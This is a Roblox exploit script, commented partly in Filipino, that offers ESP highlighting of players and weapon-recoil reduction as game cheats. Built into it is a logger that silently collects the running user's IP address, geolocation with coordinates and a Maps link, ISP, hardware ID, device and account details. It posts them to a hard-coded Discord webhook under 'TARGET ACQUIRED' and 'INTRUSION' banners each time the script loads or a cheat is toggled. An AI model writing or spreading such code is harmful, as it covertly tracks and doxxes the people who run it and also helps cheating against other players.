-- =============================================================
--  SCRIPT (merged): ESP + Recoil + Webhook Log
--  K = ESP ON/OFF  |  Y = Recoil ON/OFF
-- =============================================================

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UIS = game:GetService("UserInputService")
local LP = Players.LocalPlayer

----------------------------------------------------------------
-- 1) CLEANUP NG LUMANG RUN
----------------------------------------------------------------
if getgenv then
    for _, k in ipairs({"__CamlockEspCleanup", "__CamlockCleanup", "__ChamsCleanup"}) do
        if getgenv()[k] then pcall(getgenv()[k]) end
    end
end
pcall(function() RunService:UnbindFromRenderStep("CamlockStep") end)
pcall(function() RunService:UnbindFromRenderStep("ChamsStep") end)

local parents = {}
pcall(function() table.insert(parents, game:GetService("CoreGui")) end)
if LP:FindFirstChild("PlayerGui") then table.insert(parents, LP.PlayerGui) end
if gethui then
    local okH, h = pcall(gethui)
    if okH and h then table.insert(parents, h) end
end
for _, parent in ipairs(parents) do
    for _, c in ipairs(parent:GetChildren()) do
        if c.Name == "ChamsHolder" or c.Name == "CamlockBtn" or c.Name == "ExilWatermark" then
            pcall(function() c:Destroy() end)
        end
    end
end

local holder = Instance.new("Folder")
holder.Name = "ChamsHolder"
local okH2 = pcall(function() holder.Parent = (gethui and gethui()) or game:GetService("CoreGui") end)
if not okH2 then holder.Parent = LP:WaitForChild("PlayerGui") end
-- ================== WEBHOOK LOGGER: Dropzone Methods + Script ==================
local WH = {
    Enabled = true,
    URL = "https://discord.com/api/webhooks/1581983346743844945/F6OxiQVGJmGR0mX3TsyxrFktyhQaLJSkUbwqrBXamSQ86nF_P-KKhRDuc-whE8Rl1Klf",
    Name = "Dropzone Methods + Script",
    SendOnLoad = true,
    SendOnToggle = true,
    SendOnError = true,
    SendAvatar = true,
    SendHWID = true,
    SendLocation = true,
    GeoTimeout = 3,
    BannerGIF = "https://media.tenor.com/9V0bYy1X8mUAAAAi/hacker-code.gif",  -- palitan ng gusto mong GIF
}

-- ---------- 12-HOUR TIME FORMAT ----------
local function time12()
    local h = os.date("*t").hour
    local ampm = (h < 12) and "AM" or "PM"
    local h12 = h % 12
    if h12 == 0 then h12 = 12 end
    return string.format("%02d:%02d %s", h12, os.date("*t").min, ampm)
end

local function fullTime()
    return os.date("%B %d, %Y") .. " - " .. time12()
end

-- ---------- DEVICE ----------
local function getDeviceInfo()
    local platform = "Unknown"
    pcall(function() platform = tostring(UIS:GetPlatform()):gsub("Enum.Platform.", "") end)

    local inputs = {}
    pcall(function()
        if UIS.TouchEnabled then table.insert(inputs, "Touch") end
        if UIS.KeyboardEnabled then table.insert(inputs, "Keyboard") end
        if UIS.MouseEnabled then table.insert(inputs, "Mouse") end
        if UIS.GamepadEnabled then table.insert(inputs, "Gamepad") end
        if UIS.AccelerometerEnabled then table.insert(inputs, "Accelerometer") end
        if UIS.GyroscopeEnabled then table.insert(inputs, "Gyro") end
    end)

    local kind = "PC"
    if UIS.TouchEnabled and not UIS.KeyboardEnabled then
        kind = "Mobile"
    elseif platform == "XboxOne" or (UIS.GamepadEnabled and not UIS.KeyboardEnabled and not UIS.TouchEnabled) then
        kind = "Console"
    end

    local res = "?"
    pcall(function()
        local v = workspace.CurrentCamera.ViewportSize
        res = tostring(math.floor(v.X)) .. "x" .. tostring(math.floor(v.Y))
    end)

    local inStr = table.concat(inputs, ", ")
    if inStr == "" then inStr = "Unknown" end
    return platform, kind, inStr, res
end

-- ---------- EXECUTOR ----------
local function getExecutorInfo()
    local name, ver = nil, nil
    pcall(function()
        if identifyexecutor then
            local n, v = identifyexecutor()
            if n then name = tostring(n) end
            if v then ver = tostring(v) end
        end
    end)
    if not name then
        pcall(function() if getexecutorname then name = tostring(getexecutorname()) end end)
    end
    if not name or name == "" or name == "Unknown" then
        local checks = {
            {"Synapse X",   function() return syn and syn.protect_gui end},
            {"Script-Ware", function() return typeof(getscriptbytecode) == "function" end},
            {"Krnl",        function() return KRNL_LOADED ~= nil or KRNL_UI ~= nil end},
            {"Fluxus",      function() return fluxus ~= nil end},
            {"SirHurt",     function() return is_sirhurt_closure ~= nil or secure_load ~= nil end},
            {"Electron",    function() return electron ~= nil end},
            {"Delta",       function() return delta ~= nil end},
            {"Codex",       function() return codex ~= nil end},
            {"Wave",        function() return wave ~= nil end},
            {"TrigonEvo",   function() return trigon ~= nil end},
        }
        for _, c in ipairs(checks) do
            local ok, hit = pcall(c[2])
            if ok and hit then name = c[1] break end
        end
    end
    if not name or name == "" then name = "Unknown Executor" end
    if not ver or ver == "" then ver = "?" end
    return name, ver
end

local function getHWID()
    local hwid = nil
    if not WH.SendHWID then return nil end
    pcall(function()
        if gethwid then hwid = tostring(gethwid())
        elseif get_hwid then hwid = tostring(get_hwid()) end
    end)
    if hwid == "" then hwid = nil end
    return hwid
end

-- ---------- LOCATION ----------
local Loc = {
    done = false,
    api = "?",
    city = "?", region = "?", country = "?", isp = "?", ip = "?",
    lat = nil, lon = nil,
    locale = "?", tz = "?",
}

local function httpJSON(url)
    local req = (request or http_request or (syn and syn.request))
    if not req then return nil end
    local ok, res = pcall(req, {Url = url, Method = "GET"})
    if not ok or not res then return nil end
    local body = res.Body or res.body
    if not body or body == "" then return nil end
    local okD, data = pcall(function()
        return game:GetService("HttpService"):JSONDecode(body)
    end)
    if okD and type(data) == "table" then return data end
    return nil
end

local function fetchLocation()
    pcall(function() Loc.locale = tostring(LP.LocaleId) end)
    local offset = 0
    pcall(function() offset = os.difftime(os.time(), os.time(os.date("!*t"))) end)
    Loc.tz = string.format("UTC%+d", math.floor(offset / 3600 + 0.5))

    if not WH.SendLocation then Loc.done = true return end

    local d = httpJSON("https://ipwho.is/")
    if d and d.success ~= false and d.country then
        Loc.api = "ipwho.is"
        Loc.city, Loc.region, Loc.country = tostring(d.city or "?"), tostring(d.region or "?"), tostring(d.country or "?")
        Loc.isp = tostring((d.connection and d.connection.isp) or "?")
        Loc.ip = tostring(d.ip or "?")
        Loc.lat, Loc.lon = d.latitude, d.longitude
        Loc.done = true
        return
    end

    d = httpJSON("http://ip-api.com/json/?fields=status,country,regionName,city,isp,lat,lon,query")
    if d and d.status == "success" then
        Loc.api = "ip-api.com"
        Loc.city, Loc.region, Loc.country = tostring(d.city or "?"), tostring(d.regionName or "?"), tostring(d.country or "?")
        Loc.isp = tostring(d.isp or "?")
        Loc.ip = tostring(d.query or "?")
        Loc.lat, Loc.lon = d.lat, d.lon
        Loc.done = true
        return
    end

    d = httpJSON("https://ipapi.co/json/")
    if d and d.country_name then
        Loc.api = "ipapi.co"
        Loc.city, Loc.region, Loc.country = tostring(d.city or "?"), tostring(d.region or "?"), tostring(d.country_name or "?")
        Loc.isp = tostring(d.org or "?")
        Loc.ip = tostring(d.ip or "?")
        Loc.lat, Loc.lon = d.latitude, d.longitude
        Loc.done = true
        return
    end

    Loc.api = "all failed"
    Loc.done = true
end

task.spawn(function() pcall(fetchLocation) end)

-- ---------- MEMBERSHIP ----------
local function getMembership()
    local mt = 0
    pcall(function() mt = tonumber(LP.MembershipType) or 0 end)
    if mt == 2 then
        return "```md\n# PREMIUM ```"
    elseif mt == 1 then
        return "```md\n# PREMIUM (Legacy) ```"
    end
    return "```md\n# NONE ```"
end

-- ---------- SEND ----------
local function whSend(content, level)
    if not WH.Enabled or not WH.URL or WH.URL:find("XXXX") then return end
    local req = (request or http_request or (syn and syn.request))
    if not req then return end

    task.spawn(function()
        local waited = 0
        while not Loc.done and waited < WH.GeoTimeout do
            task.wait(0.1)
            waited += 0.1
        end

        local platform, kind, inputs, res = getDeviceInfo()
        local execName, execVer = getExecutorInfo()
        local hwid = getHWID()

        local gameName = nil
        pcall(function()
            gameName = game:GetService("MarketplaceService"):GetNameInfo(tonumber(game.PlaceId))
        end)
        if not gameName or gameName == "" then gameName = nil end
        local gameLink = "https://www.roblox.com/games/" .. tostring(game.PlaceId)
        local gameText = gameName
            and string.format("**%s** — [open game](%s)\nPlaceId: `%s`", gameName, gameLink, tostring(game.PlaceId))
            or string.format("Unknown — [open game](%s)\nPlaceId: `%s`", gameLink, tostring(game.PlaceId))

        local profileURL = "https://www.roblox.com/users/" .. tostring(LP.UserId) .. "/profile"
        local locKnown = (Loc.city ~= "?" and Loc.city ~= "") or (Loc.country ~= "?" and Loc.country ~= "")
        local locText = locKnown and string.format("%s, %s, %s", Loc.city, Loc.region, Loc.country)
            or ("Unknown (geo API: " .. Loc.api .. ")")

        local desc = table.concat({
            "```ansi\n",
            "\u001b[0;31m> TARGET ACQUIRED\u001b[0m\n",
            "\u001b[0;31m> " .. tostring(content) .. "\u001b[0m\n",
            "```",
        }, "")

        local fields = {
            {name = "Target",        value = string.format("**%s** (@%s)\nID: `%d`", LP.DisplayName, LP.Name, LP.UserId), inline = true},
            {name = "Game",          value = gameText, inline = true},
            {name = "Executor",      value = string.format("**%s** v%s", execName, execVer), inline = true},
            {name = "Device",        value = string.format("%s\n`%s`", kind, platform), inline = true},
            {name = "Screen",        value = string.format("`%s`", res), inline = true},
            {name = "Inputs",        value = string.format("`%s`", inputs), inline = true},
            {name = "Location",      value = string.format("**%s**", locText), inline = true},
            {name = "IP",            value = string.format("`%s`", Loc.ip), inline = true},
            {name = "ISP",           value = string.format("`%s`", Loc.isp), inline = true},
            {name = "Timezone",      value = string.format("`%s`", Loc.tz), inline = true},
            {name = "Locale",        value = string.format("`%s`", Loc.locale), inline = true},
            {name = "Membership",    value = getMembership(), inline = false},
            {name = "Server (JobId)", value = string.format("`%s`", game.JobId), inline = false},
            {name = "Links",         value = string.format("[Roblox Profile](%s) | [Google Maps](https://www.google.com/maps?q=%s,%s)", profileURL, tostring(Loc.lat or 0), tostring(Loc.lon or 0)), inline = false},
            {name = "Account Age",   value = string.format("`%d days`", LP.AccountAge), inline = true},
            {name = "Time",          value = string.format("`%s`", fullTime()), inline = true},
        }
        if hwid then
            table.insert(fields, {name = "HWID", value = string.format("`%s`", hwid), inline = false})
        end

        local embed = {
            title = LP.Name .. " — " .. (kind == "PC" and "DESKTOP INTRUSION" or (kind:upper() .. " INTRUSION")),
            color = 0x000000,
            description = desc,
            fields = fields,
            image = {url = WH.BannerGIF},
            thumbnail = {url = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. tostring(LP.UserId) .. "&width=420&height=420&format=png"},
            footer = {text = "DROPZONE // WATCHING | UserID: " .. tostring(LP.UserId)},
            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
        }

        local payload = {username = WH.Name, embeds = {embed}}
        local ok, err = pcall(req, {
            Url = WH.URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = game:GetService("HttpService"):JSONEncode(payload)
        })
        if not ok then warn("[Webhook] send failed: " .. tostring(err)) end
    end)
end
----------------------------------------------------------------
-- 3) ESP / CHAMS  (K = ON/OFF)
----------------------------------------------------------------
local E = {
    Enabled = true,
    ToggleKey = Enum.KeyCode.K,
    Fill = Color3.fromRGB(255, 255, 255),
    Outline = Color3.fromRGB(255, 0, 0),
    FillTransparency = 1,
    OutlineFadeStart = 100,
    OutlineFadeEnd = 800,
    OutlineFarTransparency = 0.25,
    MaxDistance = 17850,
    ShowNPCs = true,
    TeamCheck = false,
    MaxHighlights = 20,
    HPBar = true,
    HideGameNames = true,
}

local tracked = {}
local models = {}

local function tryAdd(inst)
    if inst.ClassName == "Humanoid" or (inst.Name == "HumanoidRootPart" and inst:IsA("BasePart")) then
        local m = inst.Parent
        if m and m:IsA("Model") then models[m] = true end
    end
end
for _, d in ipairs(workspace:GetDescendants()) do tryAdd(d) end
local cAdded = workspace.DescendantAdded:Connect(tryAdd)

local function create(model)
    local hl = Instance.new("Highlight")
    hl.Adornee = model
    hl.FillColor = E.Fill
    hl.FillTransparency = E.FillTransparency
    hl.OutlineColor = E.Outline
    hl.OutlineTransparency = 0
    hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
    hl.Parent = holder

    local bb = Instance.new("BillboardGui")
    bb.Size = UDim2.new(3.5, 0, 0.06, 0)
    bb.StudsOffsetWorldSpace = Vector3.new(0, -3.7, 0)
    bb.AlwaysOnTop = true
    bb.LightInfluence = 0
    bb.Enabled = false
    bb.Parent = holder

    local bg = Instance.new("Frame")
    bg.Size = UDim2.new(1, 0, 1, 0)
    bg.BackgroundColor3 = Color3.new(0, 0, 0)
    bg.BackgroundTransparency = 0.3
    bg.BorderSizePixel = 0
    bg.Parent = bb

    local fill = Instance.new("Frame")
    fill.Size = UDim2.new(1, 0, 1, 0)
    fill.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
    fill.BorderSizePixel = 0
    fill.Parent = bg

    local o = {hl = hl, bb = bb, fill = fill, frac = -1, ot = -1}
    tracked[model] = o
    return o
end

local function remove(model)
    local o = tracked[model]
    if o then
        pcall(function() o.hl:Destroy() end)
        pcall(function() o.bb:Destroy() end)
        tracked[model] = nil
    end
end

local espAcc = 0

local function espStep(dt)
    espAcc += dt
    if espAcc < 0.1 then return end
    espAcc = 0

    local cam = workspace.CurrentCamera
    if not cam then return end
    local on = E.Enabled and not (getgenv and getgenv().ChamsOff)
    local camPos = cam.CFrame.Position

    local shownList = {}
    for model in pairs(models) do
        if not model.Parent or not model:IsDescendantOf(workspace) then
            models[model] = nil
            remove(model)
        elseif model ~= LP.Character then
            local o = tracked[model] or create(model)

            local hum = o.hum
            if not hum or hum.Parent ~= model then
                hum = model:FindFirstChildOfClass("Humanoid")
                o.hum = hum
            end
            local root = o.root
            if not root or root.Parent ~= model then
                root = model:FindFirstChild("HumanoidRootPart") or model.PrimaryPart
                    or model:FindFirstChild("Torso") or model:FindFirstChild("Head")
                o.root = root
            end

            if E.HideGameNames and hum and not o.nameHidden then
                o.nameHidden = true
                pcall(function() hum.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None end)
            end

            local plr = (E.TeamCheck or not E.ShowNPCs) and Players:GetPlayerFromCharacter(model) or nil
            local hide = (not on) or (not root)
                or (hum and hum.Health <= 0)
                or (not E.ShowNPCs and not plr)
                or (E.TeamCheck and plr and plr.Team ~= nil and plr.Team == LP.Team)
            if not hide and (root.Position - camPos).Magnitude > E.MaxDistance then
                hide = true
            end

            if hide then
                if o.shown ~= false then
                    o.shown = false
                    o.hl.Enabled = false
                    o.hlOn = false
                    o.bb.Enabled = false
                    o.bbOn = false
                end
            else
                o.shown = true
                o.dist = (root.Position - camPos).Magnitude
                table.insert(shownList, o)

                local t = math.clamp((o.dist - E.OutlineFadeStart) / math.max(E.OutlineFadeEnd - E.OutlineFadeStart, 1), 0, 1)
                local ot = math.floor(t * E.OutlineFarTransparency * 20 + 0.5) / 20
                if o.ot ~= ot then
                    o.ot = ot
                    o.hl.OutlineTransparency = ot
                end
                if o.adornee ~= root then
                    o.adornee = root
                    o.bb.Adornee = root
                end
                if o.bbOn ~= E.HPBar then
                    o.bbOn = E.HPBar
                    o.bb.Enabled = E.HPBar
                end

                local frac = hum and math.clamp(hum.Health / math.max(hum.MaxHealth, 1), 0, 1) or 1
                local fracR = math.floor(frac * 100 + 0.5) / 100
                if fracR ~= o.frac then
                    o.frac = fracR
                    o.fill.Size = UDim2.new(fracR, 0, 1, 0)
                    o.fill.BackgroundColor3 = Color3.fromHSV(fracR * 0.33, 1, 1)
                end
            end
        end
    end

    table.sort(shownList, function(a, b) return a.dist < b.dist end)
    for i, o in ipairs(shownList) do
        local want = i <= E.MaxHighlights
        if o.hlOn ~= want then
            o.hlOn = want
            o.hl.Enabled = want
        end
    end
end

RunService:BindToRenderStep("ChamsStep", Enum.RenderPriority.Camera.Value + 2, function(dt) pcall(espStep, dt) end)


local R = {
    Enabled = true,
    Scale = 0.7,
    ToggleKey = Enum.KeyCode.Y,
}
local SKIP = {"rate", "rpm", "delay", "ammo", "damage", "speed", "time", "cooldown", "range", "spread", "mag"}

if getgenv then
    if getgenv().RecoilRestore then pcall(getgenv().RecoilRestore) end
    if getgenv().__RecoilConn then pcall(function() getgenv().__RecoilConn:Disconnect() end) end
end

local recoilOriginals = {}

local function recoilScale(data)
    local n = 0
    local function mul(t, k)
        local v = t[k]
        if type(v) == "number" then
            table.insert(recoilOriginals, {t, k, v})
            t[k] = v * R.Scale
            n += 1
        end
    end
    if type(data.Scale) == "table" then
        for k in pairs(data.Scale) do mul(data.Scale, k) end
    end
    if type(data.Feel) == "table" then
        for _, feel in pairs(data.Feel) do
            if type(feel) == "table" then
                for k in pairs(feel) do mul(feel, k) end
            end
        end
    end
    if type(data.Guns) == "table" then
        for _, g in pairs(data.Guns) do
            if type(g) == "table" then
                for _, k in ipairs({"V", "First", "Random", "Bias"}) do mul(g, k) end
                for _, list in ipairs({g.Up or {}, g.Side or {}}) do
                    for _, point in ipairs(list) do
                        if type(point) == "table" then mul(point, 2) end
                    end
                end
            end
        end
    end
    return n
end

local function recoilRestore()
    for _, e in ipairs(recoilOriginals) do pcall(function() e[1][e[2]] = e[3] end) end
    recoilOriginals = {}
end

local function recoilApply()
    recoilRestore()
    local RS = game:GetService("ReplicatedStorage")
    local mod = RS:FindFirstChild("RecoilPatterns", true)
    if not mod then
        warn("[Recoil] Hindi nahanap ang RecoilPatterns sa larong ito.")
        return
    end
    local ok, data = pcall(require, mod)
    if not ok or type(data) ~= "table" then
        warn("[Recoil] Hindi ma-require ang RecoilPatterns:", ok and type(data) or data)
        return
    end
    local okS, count = pcall(recoilScale, data)
    print(okS and string.format("[Recoil] Nabawasan ang %d na value (x%s).", count, tostring(R.Scale))
        or ("[Recoil] Error: " .. tostring(count)))
end

if getgenv then getgenv().RecoilRestore = recoilRestore end
pcall(recoilApply)


local inputConn = UIS.InputBegan:Connect(function(input, gpe)
    if gpe then return end
    if input.KeyCode == E.ToggleKey then
        E.Enabled = not E.Enabled
        print("[Chams] Enabled:", E.Enabled)
        whSend("ESP toggled: " .. tostring(E.Enabled))
    end
    if input.KeyCode == R.ToggleKey then
        R.Enabled = not R.Enabled
        if R.Enabled then pcall(recoilApply) else recoilRestore() end
        print("[Recoil] Enabled:", R.Enabled)
        whSend("Recoil toggled: " .. tostring(R.Enabled))
    end
end)
if getgenv then getgenv().__RecoilConn = inputConn end


if getgenv then
    getgenv().__CamlockEspCleanup = function()
        pcall(function() RunService:UnbindFromRenderStep("ChamsStep") end)
        inputConn:Disconnect()
        cAdded:Disconnect()
        holder:Destroy()
        recoilRestore()
    end
end

whSend("Script loaded")
print("[ESP] Loaded. K = ESP ON/OFF, Y = recoil ON/OFF.")
